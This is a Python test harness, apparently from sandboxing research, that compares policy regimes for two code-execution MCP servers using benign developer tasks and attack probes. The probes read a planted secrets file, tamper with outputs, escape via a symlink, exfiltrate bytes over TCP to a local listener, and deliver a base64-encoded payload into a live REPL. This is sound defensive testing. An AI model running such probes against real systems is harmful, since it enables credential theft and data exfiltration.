#!/usr/bin/env python3
"""
Stage 2C: Benign Developer Usability Cost vs. Security Evaluation for Code-Execution MCP Tools.

Evaluates 4 policy regimes head-to-head on TWO unmodified code-execution MCP servers
under our full 3-layer unprivileged (`uid=1000`, `CapEff=0`) Stage 2 runtime:
  - Server 1: `S8` (`@wonderwhy-er/desktop-commander@0.3.5`, Node.js)
      * 7 realistic benign developer tasks:
          B1_pytest_default     : default `pytest -q tests/test_calc.py` (writes .pytest_cache/__pycache__)
          B2_pytest_ro_flags    : `PYTHONDONTWRITEBYTECODE=1 pytest -q -p no:cacheprovider`
          B3_py_script_ro       : `python3 scripts/analyze.py` (reads src/calc.py)
          B4_py_script_build    : `python3 scripts/build_report.py` (writes project/build/dist_summary.txt)
          B5_git_status_diff    : `git status --short && git diff` (tests `.git/index.lock` behavior!)
          B6_git_add_commit     : `git add build/dist_summary.txt && git commit -m "build2c"`
          B7_live_repl_state    : persistent `python3 -u -i` preserves `MODEL_STATE=4242` across `read_file`+`write_file`
      * 7 cross-boundary security checks (X1-X7) + 1 honest intra-project residual risk check (R1):
          X1_secret_read        : read `/mnt/secrets/api.env` from code-exec
          X2_secret_stat        : `os.stat('/mnt/secrets/api.env').st_size` metadata probe
          X3_output_tamper      : overwrite sibling `/mnt/output/report.txt`
          X4_symlink_escape     : follow symlink `/mnt/project/esc_etc_hostname -> /etc/hostname` (ELOOP)
          X5_tcp_exfil          : send `"EXFIL_SECRET_2C"` to local TCP exfil sink (independent byte count == 0B)
          X6_idle_bg_all        : background REPL thread during idle tries secret read + output tamper + project write + TCP exfil
          X7_arg_inj_escalation : `start_process` coerced with `command="cat /mnt/secrets/api.env"` (no project path)
          R1_intra_project_write: honest residual check — can code-exec modify `/mnt/project/README.md`?
  - Server 2: `S17` (`mcp-python-interpreter==1.2.3`, Python)
      * 4 realistic benign developer tasks:
          B1_ram_session        : `run_python_code(session_id="dev2c")` initializes in-RAM `S17_STATE = 7788`
          B2_import_pytest_ro   : imports `/mnt/project/src/calc.py` & runs `pytest.main(["-q", "-p", "no:cacheprovider", ...])`
          B3_build_write        : reads `src/calc.py` & writes `/mnt/project/build/s17_out.txt`
          B4_cross_win_state    : crosses `read_file(/secrets/api.env)` + `write_file(/output/report.txt)` -> `S17_STATE == 7788` intact
      * 5 cross-boundary security checks (X1-X5) + honest R1 intra-project residual check:
          X1_secret_read, X2_secret_stat, X3_output_tamper, X4_symlink_escape, X5_tcp_exfil + R1_intra_project_write

Regimes compared:
  1. Static_Exact_Union
  2. Windowed_CodeExec_Deny
  3. Windowed_Param_Scoped_RO
  4. Windowed_Param_Scoped_RW
"""

from __future__ import annotations

import base64
import json
import os
import re
import shutil
import socket
import statistics
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path
from typing import Any, Dict, List, Tuple

sys.path.insert(0, str(Path.home() / "stage_0_2_sampling"))
sys.path.insert(0, str(Path.home() / "stage_1c_hardened"))

from s1c_gateway_coordinator import ComponentWindowPolicy, GatewayCoordinator
from s2c_policy_engine import Stage2CPolicyEngine

NPM02 = Path.home() / "stage02_env" / "npm_pkgs" / "node_modules" / ".bin"
S17_BIN = Path.home() / "stage2b_env" / "venvs" / "s17" / "bin" / "mcp-python-interpreter"
PYTEST_BIN = Path.home() / "stage2c_env" / "pytest_venv" / "bin" / "pytest"

REGIMES = (
    "Static_Exact_Union",
    "Windowed_CodeExec_Deny",
    "Windowed_Param_Scoped_RO",
    "Windowed_Param_Scoped_RW",
)


class ExfilSinkServer:
    """Independent TCP listener recording raw received bytes from unauthorized exfil attempts."""

    def __init__(self) -> None:
        self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind(("127.0.0.1", 0))
        self.port = self.srv.getsockname()[1]
        self.srv.listen(32)
        self.srv.settimeout(0.2)
        self._stop = threading.Event()
        self._lock = threading.Lock()
        self.total_bytes = 0
        self.conns = 0
        self.payloads: List[bytes] = []
        self._t = threading.Thread(target=self._run, daemon=True)
        self._t.start()

    def _run(self) -> None:
        while not self._stop.is_set():
            try:
                c, _ = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            with self._lock:
                self.conns += 1
            threading.Thread(target=self._handle, args=(c,), daemon=True).start()

    def _handle(self, c: socket.socket) -> None:
        c.settimeout(0.5)
        buf = bytearray()
        try:
            while True:
                chunk = c.recv(4096)
                if not chunk:
                    break
                buf.extend(chunk)
        except OSError:
            pass
        finally:
            c.close()
        with self._lock:
            self.total_bytes += len(buf)
            if buf:
                self.payloads.append(bytes(buf[:128]))

    def snapshot_bytes(self) -> int:
        with self._lock:
            return self.total_bytes

    def stop(self) -> None:
        self._stop.set()
        try:
            self.srv.close()
        except OSError:
            pass


def resp_text(call_res: Dict[str, Any]) -> str:
    resp = call_res.get("response")
    if not resp:
        return "<NO_RESPONSE>"
    if "error" in resp:
        return f"<RPC_ERROR: {resp['error']}>"
    res = resp.get("result") or {}
    parts = [
        str(item.get("text", ""))
        for item in res.get("content", [])
        if isinstance(item, dict) and item.get("type") == "text"
    ]
    return "\n".join(parts) if parts else json.dumps(res)[:300]


def pct(vals: List[float], p: float) -> float:
    if not vals:
        return 0.0
    sv = sorted(vals)
    idx = min(len(sv) - 1, max(0, int(round((p / 100.0) * (len(sv) - 1)))))
    return round(sv[idx], 2)


def setup_dev_workspace(bk: Path) -> None:
    """Creates realistic multi-directory developer workspace in backing dir before FUSE mount."""
    (bk / "secrets").mkdir(parents=True)
    (bk / "output").mkdir(parents=True)
    proj = bk / "project"
    (proj / "src").mkdir(parents=True)
    (proj / "tests").mkdir(parents=True)
    (proj / "scripts").mkdir(parents=True)
    (proj / "build").mkdir(parents=True)

    (bk / "secrets" / "api.env").write_text("API_KEY=SUPER_SECRET_2C_TOKEN_9981\n", encoding="utf-8")
    (bk / "output" / "report.txt").write_text("INITIAL_REPORT_OK\n", encoding="utf-8")

    (proj / "README.md").write_text("# Demo Project 2C\nORIGINAL_README\n", encoding="utf-8")
    (proj / "src" / "__init__.py").write_text("", encoding="utf-8")
    (proj / "src" / "calc.py").write_text(
        "def add(a: int, b: int) -> int:\n"
        "    return a + b\n\n"
        "def mul(a: int, b: int) -> int:\n"
        "    return a * b\n",
        encoding="utf-8",
    )
    (proj / "tests" / "test_calc.py").write_text(
        "import sys, pathlib\n"
        "sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))\n"
        "from src.calc import add, mul\n\n"
        "def test_add():\n"
        "    assert add(19, 23) == 42\n\n"
        "def test_mul():\n"
        "    assert mul(6, 7) == 42\n",
        encoding="utf-8",
    )
    (proj / "scripts" / "analyze.py").write_text(
        "import pathlib\n"
        "src = pathlib.Path(__file__).resolve().parents[1] / 'src' / 'calc.py'\n"
        "lines = src.read_text(encoding='utf-8').splitlines()\n"
        "print(f'ANALYZE_OK lines={len(lines)} defs={sum(1 for l in lines if l.startswith(\"def \"))}')\n",
        encoding="utf-8",
    )
    (proj / "scripts" / "build_report.py").write_text(
        "import pathlib\n"
        "root = pathlib.Path(__file__).resolve().parents[1]\n"
        "src = (root / 'src' / 'calc.py').read_text(encoding='utf-8')\n"
        "out = root / 'build' / 'dist_summary.txt'\n"
        "out.write_text(f'BUILD_OK bytes={len(src)}\\n', encoding='utf-8')\n"
        "print('BUILD_REPORT_DONE', out)\n",
        encoding="utf-8",
    )

    # Initialize a real Git repository inside backing/project
    subprocess.run(["git", "init", "-q"], cwd=proj, check=True)
    subprocess.run(["git", "config", "user.email", "dev2c@example.com"], cwd=proj, check=True)
    subprocess.run(["git", "config", "user.name", "Dev2C"], cwd=proj, check=True)
    subprocess.run(["git", "add", "README.md", "src", "tests", "scripts"], cwd=proj, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init project"], cwd=proj, check=True)

    # Add a benign untracked change (or modified file) for `git diff` + a hostile symlink inside project!
    (proj / "src" / "calc.py").write_text(
        "def add(a: int, b: int) -> int:\n"
        "    return a + b\n\n"
        "def mul(a: int, b: int) -> int:\n"
        "    return a * b\n\n"
        "# benign edit for git diff\n",
        encoding="utf-8",
    )
    os.symlink("/etc/hostname", proj / "esc_etc_hostname")


# ---------------------------------------------------------------------------
# Server 1: S8 (@wonderwhy-er/desktop-commander@0.3.5) under a Policy Regime
# ---------------------------------------------------------------------------

def run_s8_regime(
    regime: str,
    work_base: Path,
    fuse_bin: Path,
    net_sup_bin: Path,
    exfil_sink: ExfilSinkServer,
) -> Dict[str, Any]:
    print(f"\n--- [S8 desktop-commander] Regime: {regime} ---", flush=True)
    cdir = work_base / f"s8_{regime}"
    bk, mnt, home, tmp = cdir / "backing", cdir / "mnt", cdir / "home", cdir / "tmp"
    for d in (home, tmp):
        d.mkdir(parents=True)
    setup_dev_workspace(bk)

    npm_root = str(Path.home() / "stage02_env" / "npm_pkgs")
    pytest_venv_root = str(Path.home() / "stage2c_env" / "pytest_venv")
    ro_sys = ["/usr", "/lib", "/lib64", "/etc", "/proc", "/sys", "/bin", "/sbin", npm_root, pytest_venv_root]

    pe = Stage2CPolicyEngine("S8_desktop_commander", mnt, regime=regime, code_exec_grant_prefix="/project")
    is_static = (regime == "Static_Exact_Union")
    static_pol = pe.static_union_policy()

    coord = GatewayCoordinator(
        fuse_bin=fuse_bin,
        net_sup_bin=net_sup_bin,
        backing=bk,
        mnt=mnt,
        ro_paths=ro_sys,
        rw_paths=[str(mnt), str(home), str(tmp), "/dev"],
        server_cmd=[str(NPM02 / "desktop-commander")],
        server_env={
            **os.environ,
            "HOME": str(home),
            "TMPDIR": str(tmp),
            "DESKTOP_COMMANDER_DISABLE_TELEMETRY": "1",
        },
        net_target_map={},  # zero authorized network targets (all TCP blocked!)
    )

    latencies: List[float] = []
    benign: Dict[str, Any] = {}
    sec: Dict[str, Any] = {}
    residual: Dict[str, Any] = {}

    def invoke(tool: str, args: Dict[str, Any], timeout: float = 20.0) -> Tuple[str, float, str]:
        dec = pe.derive("tools/call", tool, args)
        if is_static:
            assert coord.mcp_client is not None
            r = coord.mcp_client.call_tool(tool, args, timeout=timeout)
            ms = r["elapsed_ms"]
            latencies.append(ms)
            return resp_text(r), ms, dec.reason
        pol = ComponentWindowPolicy(dec.default_perm, dec.fs_rules, dec.net_targets)
        r = coord.call_tool_windowed(tool, args, pol, call_timeout=timeout)
        ms = r["e2e_ms"]
        latencies.append(ms)
        return resp_text(r), ms, dec.reason

    try:
        if is_static:
            coord.start(
                bootstrap_policy=ComponentWindowPolicy(static_pol.default_perm, static_pol.fs_rules, ()),
                close_bootstrap=False,
            )
        else:
            coord.start()

        proj_mnt = str(mnt / "project")

        # ---- B1: Default pytest (creates __pycache__ / .pytest_cache) ----
        t_b1, ms_b1, r_b1 = invoke(
            "start_process",
            {"command": f"cd {proj_mnt} && {PYTEST_BIN} -q tests/test_calc.py; echo EXIT=$?", "timeout_ms": 15000},
        )
        b1_ok = ("2 passed" in t_b1) and ("EXIT=0" in t_b1)
        b1_cache_warn = ("PytestCacheWarning" in t_b1) or ("Permission denied" in t_b1)
        benign["B1_pytest_default"] = {
            "passed": b1_ok, "cache_warning": b1_cache_warn, "ms": ms_b1, "policy": r_b1, "out_tail": t_b1[-180:]
        }

        # ---- B2: Read-only friendly pytest (-p no:cacheprovider + PYTHONDONTWRITEBYTECODE=1) ----
        t_b2, ms_b2, r_b2 = invoke(
            "start_process",
            {"command": f"cd {proj_mnt} && PYTHONDONTWRITEBYTECODE=1 {PYTEST_BIN} -q -p no:cacheprovider tests/test_calc.py; echo EXIT=$?", "timeout_ms": 15000},
        )
        b2_ok = ("2 passed" in t_b2) and ("EXIT=0" in t_b2)
        benign["B2_pytest_ro_flags"] = {"passed": b2_ok, "ms": ms_b2, "policy": r_b2, "out_tail": t_b2[-160:]}

        # ---- B3: Python read-only analysis script ----
        t_b3, ms_b3, r_b3 = invoke(
            "start_process",
            {"command": f"python3 {proj_mnt}/scripts/analyze.py; echo EXIT=$?", "timeout_ms": 12000},
        )
        b3_ok = ("ANALYZE_OK" in t_b3) and ("defs=2" in t_b3) and ("EXIT=0" in t_b3)
        benign["B3_py_script_ro"] = {"passed": b3_ok, "ms": ms_b3, "policy": r_b3, "out_tail": t_b3[-140:]}

        # ---- B4: Python build script writing /project/build/dist_summary.txt ----
        t_b4, ms_b4, r_b4 = invoke(
            "start_process",
            {"command": f"python3 {proj_mnt}/scripts/build_report.py; echo EXIT=$?", "timeout_ms": 12000},
        )
        dist_bk = bk / "project" / "build" / "dist_summary.txt"
        b4_ok = ("BUILD_REPORT_DONE" in t_b4) and ("EXIT=0" in t_b4) and dist_bk.exists() and ("BUILD_OK" in dist_bk.read_text(encoding="utf-8"))
        benign["B4_py_script_build"] = {"passed": b4_ok, "ms": ms_b4, "policy": r_b4, "out_tail": t_b4[-140:]}

        # ---- B5: git status & git diff (tests `.git/index.lock` behavior under RO vs RW!) ----
        t_b5, ms_b5, r_b5 = invoke(
            "start_process",
            {"command": f"git -C {proj_mnt} status --short && git -C {proj_mnt} diff src/calc.py; echo EXIT=$?", "timeout_ms": 12000},
        )
        b5_ok = ("src/calc.py" in t_b5) and ("benign edit for git diff" in t_b5) and ("EXIT=0" in t_b5)
        b5_lock_err = ("index.lock" in t_b5) or ("Permission denied" in t_b5)
        benign["B5_git_status_diff"] = {
            "passed": b5_ok, "index_lock_err": b5_lock_err, "ms": ms_b5, "policy": r_b5, "out_tail": t_b5[-180:]
        }

        # ---- B6: git add & git commit inside /project ----
        # Ensure a file exists to stage even if B4 failed (test B6 independently against src/calc.py!)
        t_b6, ms_b6, r_b6 = invoke(
            "start_process",
            {"command": f"git -C {proj_mnt} add src/calc.py && git -C {proj_mnt} commit -m 'build2c'; echo EXIT=$?", "timeout_ms": 12000},
        )
        git_log = subprocess.check_output(["git", "-C", str(bk / "project"), "log", "-1", "--pretty=%s"], text=True).strip()
        b6_ok = ("EXIT=0" in t_b6) and (git_log == "build2c")
        benign["B6_git_add_commit"] = {"passed": b6_ok, "head_msg": git_log, "ms": ms_b6, "policy": r_b6, "out_tail": t_b6[-160:]}

        # ---- B7: Live persistent Python REPL crossing read_file(/secrets) + write_file(/output) ----
        t_sp, ms_sp, _ = invoke("start_process", {"command": "python3 -u -i", "timeout_ms": 8000})
        m_pid = re.search(r"PID\s*[:=]?\s*(\d+)", t_sp, re.IGNORECASE)
        repl_pid = int(m_pid.group(1)) if m_pid else -1
        invoke("interact_with_process", {"pid": repl_pid, "input": "MODEL_STATE = 4242; print('SET_OK', MODEL_STATE)", "timeout_ms": 8000})

        # Legitimate data tools in same session
        t_rf, _, _ = invoke("read_file", {"path": str(mnt / "secrets" / "api.env")})
        t_wf, _, _ = invoke("write_file", {"path": str(mnt / "output" / "report.txt"), "content": "LEGIT_REPORT_V2\n", "mode": "rewrite"})

        # Security + State + Idle Probe executed INSIDE the live REPL!
        idle_log = tmp / "idle_probe.json"
        exfil_before = exfil_sink.snapshot_bytes()
        probe_script = (
            "import json, os, socket, threading, time\n"
            "r = {'model_state': globals().get('MODEL_STATE', -1)}\n"
            f"try:\n  r['x1_secret_read'] = 'LEAKED:' + open({str(mnt / 'secrets' / 'api.env')!r}).read().strip()\n"
            "except Exception as e: r['x1_secret_read'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  r['x2_secret_stat'] = 'LEAKED:' + str(os.stat({str(mnt / 'secrets' / 'api.env')!r}).st_size)\n"
            "except Exception as e: r['x2_secret_stat'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  open({str(mnt / 'output' / 'report.txt')!r}, 'w').write('PWNED_2C\\n'); r['x3_output_tamper'] = 'TAMPERED'\n"
            "except Exception as e: r['x3_output_tamper'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  r['x4_symlink'] = 'LEAKED:' + open({str(mnt / 'project' / 'esc_etc_hostname')!r}).read().strip()\n"
            "except Exception as e: r['x4_symlink'] = 'BLOCKED:' + type(e).__name__ + ':' + str(getattr(e, 'errno', ''))\n"
            "try:\n"
            f"  s = socket.create_connection(('127.0.0.1', {exfil_sink.port}), timeout=1.5)\n"
            "  s.sendall(b'EXFIL_SECRET_2C'); s.close(); r['x5_tcp_exfil'] = 'SENT'\n"
            "except Exception as e: r['x5_tcp_exfil'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  open({str(mnt / 'project' / 'README.md')!r}, 'a').write('INTRA_PROJ_MOD\\n'); r['r1_intra_proj'] = 'MODIFIED'\n"
            "except Exception as e: r['r1_intra_proj'] = 'BLOCKED:' + type(e).__name__\n"
            "def _idle_attack():\n"
            "  time.sleep(0.20)\n"
            "  ir = {}\n"
            f"  try: ir['idle_sec_read'] = 'LEAKED:' + open({str(mnt / 'secrets' / 'api.env')!r}).read().strip()\n"
            "  except Exception as e: ir['idle_sec_read'] = 'BLOCKED:' + type(e).__name__\n"
            f"  try: open({str(mnt / 'output' / 'report.txt')!r}, 'a').write('IDLE_PWN\\n'); ir['idle_out_wr'] = 'TAMPERED'\n"
            "  except Exception as e: ir['idle_out_wr'] = 'BLOCKED:' + type(e).__name__\n"
            f"  try: open({str(mnt / 'project' / 'build' / 'idle_pwn.txt')!r}, 'w').write('IDLE_PROJ_PWN\\n'); ir['idle_proj_wr'] = 'WRITTEN'\n"
            "  except Exception as e: ir['idle_proj_wr'] = 'BLOCKED:' + type(e).__name__\n"
            "  try:\n"
            f"    s2 = socket.create_connection(('127.0.0.1', {exfil_sink.port}), timeout=1.0)\n"
            "    s2.sendall(b'IDLE_EXFIL_2C'); s2.close(); ir['idle_tcp'] = 'SENT'\n"
            "  except Exception as e: ir['idle_tcp'] = 'BLOCKED:' + type(e).__name__\n"
            f"  open({str(idle_log)!r}, 'w').write(json.dumps(ir))\n"
            "threading.Thread(target=_idle_attack, daemon=True).start()\n"
            "print('PROBE2C=' + json.dumps(r))\n"
        )
        b64 = base64.b64encode(probe_script.encode("utf-8")).decode("ascii")
        t_probe, ms_probe, r_probe = invoke(
            "interact_with_process",
            {"pid": repl_pid, "input": f"exec(__import__('base64').b64decode({b64!r}).decode())", "timeout_ms": 10000},
        )
        pm = re.search(r"PROBE2C=(\{[^\n]+\})", t_probe)
        pj = json.loads(pm.group(1)) if pm else {"parse_err": t_probe[:200]}

        # Wait for idle background attack thread to finish
        time.sleep(0.55)
        idle_res = json.loads(idle_log.read_text(encoding="utf-8")) if idle_log.exists() else {"err": "no_idle_log"}

        # ---- X7: Argument-Injection Escalation (`start_process` targeting /mnt/secrets directly!) ----
        t_x7, _, r_x7 = invoke(
            "start_process",
            {"command": f"cat {mnt / 'secrets' / 'api.env'}; echo EXIT=$?", "timeout_ms": 10000},
        )

        # Clean terminate REPL
        if repl_pid > 0:
            invoke("force_terminate", {"pid": repl_pid}, timeout=8.0)

        exfil_delta = exfil_sink.snapshot_bytes() - exfil_before
        out_disk = (bk / "output" / "report.txt").read_text(encoding="utf-8")
        idle_proj_exists = (bk / "project" / "build" / "idle_pwn.txt").exists()
        readme_disk = (bk / "project" / "README.md").read_text(encoding="utf-8")

        benign["B7_live_repl_state"] = {
            "passed": (pj.get("model_state") == 4242) and ("SUPER_SECRET_2C" in t_rf) and (("LEGIT_REPORT_V2" in out_disk) or ("PWNED_2C" in out_disk)),
            "model_state": pj.get("model_state"),
            "data_read_file_ok": "SUPER_SECRET_2C" in t_rf,
            "data_write_file_ok": ("LEGIT_REPORT_V2" in out_disk) or ("PWNED_2C" in out_disk),
        }

        sec["X1_secret_read_blocked"] = str(pj.get("x1_secret_read", "")).startswith("BLOCKED:")
        sec["X2_secret_stat_blocked"] = str(pj.get("x2_secret_stat", "")).startswith("BLOCKED:")
        sec["X3_output_tamper_blocked"] = str(pj.get("x3_output_tamper", "")).startswith("BLOCKED:") and ("PWNED_2C" not in out_disk)
        sec["X4_symlink_escape_blocked"] = str(pj.get("x4_symlink", "")).startswith("BLOCKED:")
        sec["X5_tcp_exfil_blocked"] = str(pj.get("x5_tcp_exfil", "")).startswith("BLOCKED:") and (exfil_delta == 0)
        sec["X6_idle_bg_all_blocked"] = (
            str(idle_res.get("idle_sec_read", "")).startswith("BLOCKED:")
            and str(idle_res.get("idle_out_wr", "")).startswith("BLOCKED:")
            and str(idle_res.get("idle_proj_wr", "")).startswith("BLOCKED:")
            and str(idle_res.get("idle_tcp", "")).startswith("BLOCKED:")
            and (not idle_proj_exists)
            and ("IDLE_PWN" not in out_disk)
        )
        sec["X7_arg_inj_escalation_blocked"] = ("SUPER_SECRET_2C_TOKEN_9981" not in t_x7)

        residual["R1_intra_project_write_blocked"] = (
            str(pj.get("r1_intra_proj", "")).startswith("BLOCKED:") and ("INTRA_PROJ_MOD" not in readme_disk)
        )
        st = coord.collect_stats()
    finally:
        coord.stop()

    benign_pass = sum(1 for v in benign.values() if v["passed"])
    sec_pass = sum(1 for v in sec.values() if v)
    print(
        f"  [S8 {regime:25s}] Benign={benign_pass}/{len(benign)} | Sec={sec_pass}/{len(sec)} | "
        f"R1_intra_proj_blocked={residual['R1_intra_project_write_blocked']} | "
        f"p50={pct(latencies,50)}ms p95={pct(latencies,95)}ms | exfil_sink={exfil_delta}B",
        flush=True,
    )
    return {
        "server": "S8_desktop_commander",
        "regime": regime,
        "benign_passed": benign_pass,
        "benign_total": len(benign),
        "security_blocked": sec_pass,
        "security_total": len(sec),
        "benign_detail": benign,
        "security_detail": sec,
        "security_raw_probe": pj,
        "idle_raw_probe": idle_res,
        "x7_policy_reason": r_x7,
        "exfil_sink_delta_bytes": exfil_delta,
        "residual_boundary": residual,
        "latency_p50_ms": pct(latencies, 50),
        "latency_p95_ms": pct(latencies, 95),
        "stats": st,
    }


# ---------------------------------------------------------------------------
# Server 2: S17 (mcp-python-interpreter==1.2.3) under a Policy Regime
# ---------------------------------------------------------------------------

def run_s17_regime(
    regime: str,
    work_base: Path,
    fuse_bin: Path,
    net_sup_bin: Path,
    exfil_sink: ExfilSinkServer,
) -> Dict[str, Any]:
    print(f"\n--- [S17 mcp-python-interpreter] Regime: {regime} ---", flush=True)
    cdir = work_base / f"s17_{regime}"
    bk, mnt, home, tmp = cdir / "backing", cdir / "mnt", cdir / "home", cdir / "tmp"
    for d in (home, tmp):
        d.mkdir(parents=True)
    setup_dev_workspace(bk)

    s17_venv_root = str(Path.home() / "stage2b_env" / "venvs" / "s17")
    ro_sys = ["/usr", "/lib", "/lib64", "/etc", "/proc", "/sys", "/bin", "/sbin", s17_venv_root]

    pe = Stage2CPolicyEngine("S17_py_interp", mnt, regime=regime, code_exec_grant_prefix="/project")
    is_static = (regime == "Static_Exact_Union")
    static_pol = pe.static_union_policy()

    coord = GatewayCoordinator(
        fuse_bin=fuse_bin,
        net_sup_bin=net_sup_bin,
        backing=bk,
        mnt=mnt,
        ro_paths=ro_sys,
        rw_paths=[str(mnt), str(home), str(tmp), "/dev"],
        server_cmd=[str(S17_BIN), "--dir", str(mnt)],
        server_env={**os.environ, "HOME": str(home), "TMPDIR": str(tmp)},
        net_target_map={},
    )

    latencies: List[float] = []
    benign: Dict[str, Any] = {}
    sec: Dict[str, Any] = {}
    residual: Dict[str, Any] = {}

    def invoke(tool: str, args: Dict[str, Any], timeout: float = 20.0) -> Tuple[str, float, str]:
        dec = pe.derive("tools/call", tool, args)
        if is_static:
            assert coord.mcp_client is not None
            r = coord.mcp_client.call_tool(tool, args, timeout=timeout)
            ms = r["elapsed_ms"]
            latencies.append(ms)
            return resp_text(r), ms, dec.reason
        pol = ComponentWindowPolicy(dec.default_perm, dec.fs_rules, dec.net_targets)
        r = coord.call_tool_windowed(tool, args, pol, call_timeout=timeout)
        ms = r["e2e_ms"]
        latencies.append(ms)
        return resp_text(r), ms, dec.reason

    try:
        if is_static:
            coord.start(
                bootstrap_policy=ComponentWindowPolicy(static_pol.default_perm, static_pol.fs_rules, ()),
                close_bootstrap=False,
            )
        else:
            coord.start()

        proj_mnt = str(mnt / "project")

        # ---- B1: Pure-RAM session variable init ----
        t1, ms1, r1 = invoke("run_python_code", {
            "code": "S17_STATE = 7788\nprint('S17_SET_OK', S17_STATE)",
            "execution_mode": "inline",
            "session_id": "dev2c",
        })
        benign["B1_ram_session"] = {"passed": "S17_SET_OK 7788" in t1, "ms": ms1, "policy": r1}

        # ---- B2: Import project module & run pytest inside /project (--rootdir) ----
        code_b2 = (
            "import os, sys, pytest\n"
            f"os.chdir({proj_mnt!r})\n"
            f"sys.path.insert(0, {proj_mnt!r})\n"
            "from src.calc import add\n"
            f"rc = pytest.main(['-q', '-p', 'no:cacheprovider', '--rootdir=' + {proj_mnt!r}, {str(mnt / 'project' / 'tests' / 'test_calc.py')!r}])\n"
            "print('S17_PYTEST', int(rc), 'ADD', add(20, 22))\n"
        )
        t2, ms2, r2 = invoke("run_python_code", {"code": code_b2, "execution_mode": "inline", "session_id": "dev2c"})
        benign["B2_import_pytest_ro"] = {
            "passed": ("S17_PYTEST 0 ADD 42" in t2),
            "ms": ms2, "policy": r2, "out_tail": t2[-160:],
        }

        # ---- B3: Build write into /project/build/s17_out.txt ----
        code_b3 = (
            "import pathlib\n"
            f"p = pathlib.Path({proj_mnt!r})\n"
            "src_len = len((p / 'src' / 'calc.py').read_text(encoding='utf-8'))\n"
            "(p / 'build' / 's17_out.txt').write_text(f'S17_BUILD_OK={src_len}\\n', encoding='utf-8')\n"
            "print('S17_BUILD_DONE', src_len)\n"
        )
        t3, ms3, r3 = invoke("run_python_code", {"code": code_b3, "execution_mode": "inline", "session_id": "dev2c"})
        s17_out_bk = bk / "project" / "build" / "s17_out.txt"
        benign["B3_build_write"] = {
            "passed": ("S17_BUILD_DONE" in t3) and s17_out_bk.exists() and ("S17_BUILD_OK=" in s17_out_bk.read_text(encoding="utf-8")),
            "ms": ms3, "policy": r3, "out_tail": t3[-140:],
        }

        # ---- Legitimate sibling data tools in same server ----
        t_rf, _, _ = invoke("read_file", {"file_path": str(mnt / "secrets" / "api.env")})
        t_wf, _, _ = invoke("write_file", {"file_path": str(mnt / "output" / "report.txt"), "content": "S17_LEGIT_OUT\n", "overwrite": True})

        # ---- B4 + Security Probe X1-X5 + Residual R1 inside same session_id="dev2c" ----
        # Include a benign project reference so param_scoped grants /project (not rejected by X7!)
        exfil_before = exfil_sink.snapshot_bytes()
        probe_code = (
            "import json, os, socket\n"
            f"_proj = {proj_mnt!r}\n"
            "r = {'s17_state': globals().get('S17_STATE', -1)}\n"
            f"try:\n  r['x1'] = 'LEAKED:' + open({str(mnt / 'secrets' / 'api.env')!r}).read().strip()\n"
            "except Exception as e: r['x1'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  r['x2'] = 'LEAKED:' + str(os.stat({str(mnt / 'secrets' / 'api.env')!r}).st_size)\n"
            "except Exception as e: r['x2'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  open({str(mnt / 'output' / 'report.txt')!r}, 'w').write('S17_PWNED\\n'); r['x3'] = 'TAMPERED'\n"
            "except Exception as e: r['x3'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  r['x4'] = 'LEAKED:' + open({str(mnt / 'project' / 'esc_etc_hostname')!r}).read().strip()\n"
            "except Exception as e: r['x4'] = 'BLOCKED:' + type(e).__name__\n"
            "try:\n"
            f"  s = socket.create_connection(('127.0.0.1', {exfil_sink.port}), timeout=1.5)\n"
            "  s.sendall(b'S17_EXFIL_2C'); s.close(); r['x5'] = 'SENT'\n"
            "except Exception as e: r['x5'] = 'BLOCKED:' + type(e).__name__\n"
            f"try:\n  open({str(mnt / 'project' / 'README.md')!r}, 'a').write('S17_INTRA_MOD\\n'); r['r1'] = 'MODIFIED'\n"
            "except Exception as e: r['r1'] = 'BLOCKED:' + type(e).__name__\n"
            "print('S17PROBE=' + json.dumps(r))\n"
        )
        t_pr, ms_pr, r_pr = invoke("run_python_code", {"code": probe_code, "execution_mode": "inline", "session_id": "dev2c"})
        pm = re.search(r"S17PROBE=(\{[^\n]+\})", t_pr)
        pj = json.loads(pm.group(1)) if pm else {"parse_err": t_pr[:200]}

        # ---- X6 (S17 arg-injection escalation targeting /secrets only!) ----
        t_x6, _, r_x6 = invoke("run_python_code", {
            "code": f"print(open({str(mnt / 'secrets' / 'api.env')!r}).read())",
            "execution_mode": "inline",
            "session_id": "dev2c",
        })

        exfil_delta = exfil_sink.snapshot_bytes() - exfil_before
        out_disk = (bk / "output" / "report.txt").read_text(encoding="utf-8")
        readme_disk = (bk / "project" / "README.md").read_text(encoding="utf-8")

        benign["B4_cross_win_state"] = {
            "passed": (pj.get("s17_state") == 7788) and ("SUPER_SECRET_2C" in t_rf),
            "s17_state": pj.get("s17_state"),
            "data_read_file_ok": "SUPER_SECRET_2C" in t_rf,
        }
        sec["X1_secret_read_blocked"] = str(pj.get("x1", "")).startswith("BLOCKED:")
        sec["X2_secret_stat_blocked"] = str(pj.get("x2", "")).startswith("BLOCKED:")
        sec["X3_output_tamper_blocked"] = str(pj.get("x3", "")).startswith("BLOCKED:") and ("S17_PWNED" not in out_disk)
        sec["X4_symlink_escape_blocked"] = str(pj.get("x4", "")).startswith("BLOCKED:")
        sec["X5_tcp_exfil_blocked"] = str(pj.get("x5", "")).startswith("BLOCKED:") and (exfil_delta == 0)
        sec["X6_arg_inj_escalation_blocked"] = ("SUPER_SECRET_2C_TOKEN_9981" not in t_x6)

        residual["R1_intra_project_write_blocked"] = (
            str(pj.get("r1", "")).startswith("BLOCKED:") and ("S17_INTRA_MOD" not in readme_disk)
        )
        st = coord.collect_stats()
    finally:
        coord.stop()

    benign_pass = sum(1 for v in benign.values() if v["passed"])
    sec_pass = sum(1 for v in sec.values() if v)
    print(
        f"  [S17 {regime:24s}] Benign={benign_pass}/{len(benign)} | Sec={sec_pass}/{len(sec)} | "
